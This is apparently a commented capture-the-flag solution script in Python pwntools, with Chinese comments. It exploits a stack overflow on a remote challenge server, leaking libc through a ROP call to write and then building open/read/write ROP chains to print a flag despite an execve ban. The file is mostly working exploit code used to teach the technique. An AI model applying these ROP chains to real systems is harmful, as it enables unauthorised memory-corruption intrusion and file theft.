# 利用seccomp-tools dump ./pwn指令，可以看到保护情况。
# 如果禁用了execve等指令，就需要使用orw来调用了。
# 也就是这道题的情况。
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
# p = process('./pwn')
p = remote('ctf.npusec.org.cn',10702)
elf=ELF("./pwn")
libc=ELF('./libc.so.6')
def debug(x=''):
    gdb.attach(p,x)
    pause()

# debug()
main_addr=elf.sym["main"]
# 上面这条指令是main函数的绝对地址（如果无PIE）或相对地址（有PIE）
"""Gadgets information
============================================================
0x00000000004011fd : pop rbp ; ret
0x00000000004013ac : pop rdi ; ret
0x00000000004013b0 : pop rdx ; ret
0x00000000004013ae : pop rsi ; ret
0x000000000040101a : ret
0x000000000040136f : ret 0x2be
0x00000000004013f9 : ret 0x8b48
0x000000000040128f : ret 0xc600
0x000000000040105a : ret 0xffff

Unique gadgets found: 9"""
# 以上这些信息是通过这条指令实现的：
# ROPgadget --binary ./pwn --only "pop|ret"
# 然后可以摘出以下的地址信息
ret_addr=0x40101a
pop_rdi_ret_addr=0x4013ac
pop_rsi_ret_addr=0x4013ae
pop_rdx_ret_addr=0x4013b0

write_got=elf.got["write"]
write_plt=elf.plt["write"]
#write是外部函数，只有外部函数采用got表和plt表找地址。

nop=b'a'*0x38
# 这是通过画栈得到的。

payload_1=(
    nop+
    p64(pop_rdi_ret_addr)+p64(1)+
    p64(pop_rsi_ret_addr)+p64(write_got)+
    p64(pop_rdx_ret_addr)+p64(0x8)+
    p64(write_plt)+
    p64(main_addr)
)
# write函数需要三个参数，第一个是1，第二个是输出字符串的首地址，
# 第三个是输出的字节数。后面，跟着要执行的函数地址，
# 还有返回地址，是主函数的地址，因为main函数还要接着用。
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_1)
# 这里刚好是fgets函数的后面，看ida就懂了。



p.recv(53)
# 通过print(p.recv(1000))语句调试得到，实际上是msg2先被write出来，
# 才收到了地址。而msg2的长度恰为53。
write_addr=u64(p.recv(8))
print(hex(write_addr))

libc_base=write_addr-libc.symbols['write']
# 得到这次的libc基址

open_addr=libc_base+libc.sym["open"]
read_addr=libc_base+libc.sym["read"]
write_addr=libc_base+libc.sym["write"]
bin_sh_addr=libc_base+next(libc.search(b"/bin/sh"))
bss_addr=elf.bss()+0x500
# PIE未开启，得到.bss段的绝对地址。这里多加了一段0x500是避免将一些全局变量覆盖了。
# 一般.bss段的长度超过0x1000。

payload_2=(
    nop+
    p64(pop_rdi_ret_addr)+p64(0)+
    p64(pop_rsi_ret_addr)+p64(bss_addr)+
    p64(pop_rdx_ret_addr)+p64(0x8)+
    p64(read_addr)+
    p64(main_addr)
)
# 调用read函数的payload，第一个参数是0，表示标准输入（stdin）
# 第二个参数是写入的缓冲区地址，这里是.bss表
# 第三个参数表示读8字节

p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_2)
p.recv(53)
p.send(b"flag\x00\x00\x00\x00")
# 和上面的payload对照起来理解，这里实际上是将flag这个字符串写入.bss表。
# read函数设置了至少读入8个字节，并且字符串的结尾必须跟一个空字符。填入4个\0是明智的选择。

payload_3=(
    nop+
    p64(pop_rdi_ret_addr)+p64(bss_addr)+
    p64(pop_rsi_ret_addr)+p64(0)+
    p64(pop_rdx_ret_addr)+p64(0)+
    p64(open_addr)+
    p64(main_addr)
)
# 调用open函数的payload，
# 第一个参数表示将要打开的文件的地址
# 第二个参数0表示只读模式
# 第三个参数在只读模式下可以忽略，此处填0
# 该函数的返回值是文件描述符，0表示标准输入（stdin），
# 1表示标准输出（stdout），2表示标准错误信息（stderr）
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_3)

payload_4=(
    nop+
    p64(pop_rdi_ret_addr)+p64(3)+
    p64(pop_rsi_ret_addr)+p64(bss_addr)+
    p64(pop_rdx_ret_addr)+p64(0x100)+
    p64(read_addr)+
    p64(main_addr)
)
# 调用read函数的payload，
# 第一个参数3很有意思，因为之前的open函数打开了一个文件，
# 其返回值就是该函数的第一个参数。
# 012三个数字都被占用了，可以推测这里参数应当是3。
# 第二个参数是写入的位置。
# 第三个参数是读取的字节数，随便写一个256，应当够用。
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_4)

payload_5=(
    nop+
    p64(pop_rdi_ret_addr)+p64(1)+
    p64(pop_rsi_ret_addr)+p64(bss_addr)+
    p64(pop_rdx_ret_addr)+p64(0x100)+
    p64(write_addr)+
    p64(main_addr)
)
# 调用write函数的payload，可以将flag直接打印出来了！
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_5)
p.interactive()
# 要记得加上最后一句，不然看不到flag被打印。

